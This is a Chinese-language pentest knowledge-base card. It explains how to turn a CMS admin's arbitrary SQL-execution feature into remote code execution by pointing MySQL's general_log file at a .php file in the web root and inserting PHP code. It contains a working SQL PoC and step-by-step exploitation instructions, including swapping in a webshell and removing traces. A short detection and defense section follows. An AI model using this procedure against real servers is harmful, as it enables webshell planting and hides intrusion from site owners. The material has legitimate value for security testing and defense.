---
id: web-php-rce-kyxscms-admin-sqlexecute-general-log-webshell
title: 后台 SQL 执行功能 getshell：select 被跳过时用 create/insert 把 PHP 写进 general_log 文件
type: scenario
domain: web
path: web/php/rce
technique: admin-sql-console-general-log-webshell
tags:
- php
- rce
- mysql
- general-log
- webshell
- admin
- sqlexecute
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-14'
verification:
  verified_by: V1199
  verified_at: '2026-12-14T00:59:19+08:00'
  notes: 已对照原文及全部13张图片核对；后台SQL执行入口、select被跳过故用create+insert写入general_log、secure_file_priv为NULL、123.php日志内容与phpinfo回显均与卡片一致；原文未给CMS版本仅说明基于ThinkPHP5.1，affected_versions未填正确
url: /docs/web/php/rce/web-php-rce-kyxscms-admin-sqlexecute-general-log-webshell/
draft: false
kb_aliases:
- 后台 SQL 执行 getshell
- general_log 写 webshell
- secure_file_priv 为空写马
- create table 绕过 select 跳过
- MySQL 日志写 shell
- KYXSCMS SQL 执行
---

## 一句话结论

当 CMS 后台提供「SQL 语句执行」功能（`Db::execute` 执行非 select 语句）而数据库 `secure_file_priv` 为空、无法 `into outfile` 时，可用该功能依次执行 `set global general_log=On; set global general_log_file='<Web 目录>/xxx.php'; create table tmp(...); insert into tmp values("<?php ... ?>"); drop table tmp; set global general_log=Off;`——general log 会把含 PHP 代码的 SQL 原文写进 Web 目录下的 .php 文件，访问即 getshell。

## 原理

- **后台 SQL 执行入口**：如 `Tool.php->sqlexecute()` 取 POST `sql`，把 `{pre}` 替换为表前缀后交给 ThinkPHP 的 `Db::execute($sql)`；代码对 `strtolower(substr($sql,0,6))=="select"` 的语句直接空分支（不执行），其余语句原样执行。
- **为什么用 create/insert 而不是 select**：常规 general_log 写马用 `select '<?php ...?>'`，但该入口会跳过所有 select 语句；此外查询报错不会写进 general log（只有成功执行的语句才记录），所以要选一条「成功执行且 SQL 原文含 PHP 代码」的语句——`insert into tmp (value) values ("<?php phpinfo(); ?>")` 正好满足，general log 会原文记录整条 insert。
- **general_log 机制**：`general_log=On` 时 MySQL 把每条收到的语句写入 `general_log_file`（可 `set global` 修改路径，需相应权限）；把路径指向 Web 目录下的 `.php`，日志内容中的 `<?php ... ?>` 即成为可执行代码。日志同时含时间戳/连接等文本，但 PHP 只执行标签内代码，其余按 HTML 输出，不影响利用。
- **secure_file_priv 为空**：`show global variables like '%secure%'` 显示 `secure_file_priv = NULL`（空值），`into outfile`/`dumpfile` 被禁止，因此改走 general_log。
- **权限前提**：`set global` 需要 SUPER/SYSTEM_VARIABLES_ADMIN 等权限；这类 CMS 常以 root 连库，满足条件。
- **收尾**：写完立刻 `set global general_log=Off` 并 drop 临时表，减少日志体积与痕迹。

## 触发条件

- 目标后台存在任意 SQL 执行功能（管理员权限），且非 select 语句会被真正执行。
- 数据库账号有修改全局变量的权限（常见为 root）。
- 已知 Web 根绝对路径（phpinfo、报错、路径泄露等），且 MySQL 进程对目标目录可写。
- `secure_file_priv` 为空或指向不可用目录，outfile 路线不可行。

## 利用步骤

1. 确认后台 SQL 执行点可用，并用 `show global variables like '%secure%'` 确认 `secure_file_priv` 为空。
2. 确认/猜测 Web 根路径（如 `D:\phpstudy_pro\WWW\`）。
3. 依次执行：开 general_log → 设日志文件为 Web 目录下 `123.php` → 建临时表 → insert PHP 代码 → drop 表 → 关 general_log。
4. 访问 `http://target/123.php` 验证代码执行（页面先输出日志文本，再执行 PHP 标签内代码）。
5. 需要稳定控制时，把 payload 换成一句话/文件管理代码，并清理日志文件。

## PoC

```sql
set global general_log=On;
set global general_log_file="D:\\phpstudy_pro\\WWW\\123.php";
create table tmp (value varchar(25));
insert into tmp (value) values ("<?php phpinfo(); ?>");
drop table tmp;
set global general_log=Off;
```

```text
# 写入后的 123.php 日志片段（含成功执行的语句原文）
2020-03-26T11:30:43.213025Z 46 Execute insert into tmp (value) values ("<?php phpinfo(); ?>")
```

说明：原文在 ThinkPHP 5.1 小说 CMS 后台实测，`secure_file_priv=NULL`，按上述语句写入 123.php 后访问执行 phpinfo。仅限授权环境。

## 变体与关联

- [[pentest-initial-access-mysql-3306-weak-password-general-log-webshell]]：同一 general_log 原语，但入口是 3306 弱口令直连、用 `select` 写日志；本卡是 Web 后台 SQL 执行入口、select 被跳过时改用 create/insert。
- [[pentest-initial-access-mysql-outfile-webshell-apache-config-webroot]]、[[pentest-initial-access-mysql-weak-password-outfile-webshell]]：`secure_file_priv` 放开时的 outfile/dumpfile 写马路线，与本卡互为替代。
- [[web-generic-sqli-mssql-backup-sp-makewebtask-webshell]]：其它数据库「借日志/备份过程写 webshell」的同类思路。
- 变体：若 general_log 被禁用或权限不足，可尝试 `slow_query_log`、binlog 落地路径、`into dumpfile`（若 secure_file_priv 允许）、UDF 等。
- 边界：`set global` 权限、MySQL 进程对 Web 目录写权限、路径必须绝对且转义正确；select 被跳过的实现差异决定 payload 形态。

## 检测与防御

- **修复**：后台不提供任意 SQL 执行功能（或仅允许只读查询）；数据库账号最小权限，禁用 SUPER/全局变量修改。
- **加固**：`secure_file_priv` 指向不可写目录；MySQL 进程用户对 Web 目录无写权限；Web 目录禁止日志类文件解析。
- **检测**：审计 `set global general_log`、`general_log_file` 指向 Web 目录、临时表 create/insert/drop 的连续操作；Web 目录出现含 MySQL 日志时间戳的 .php 文件；后台 SQL 执行接口的异常语句。
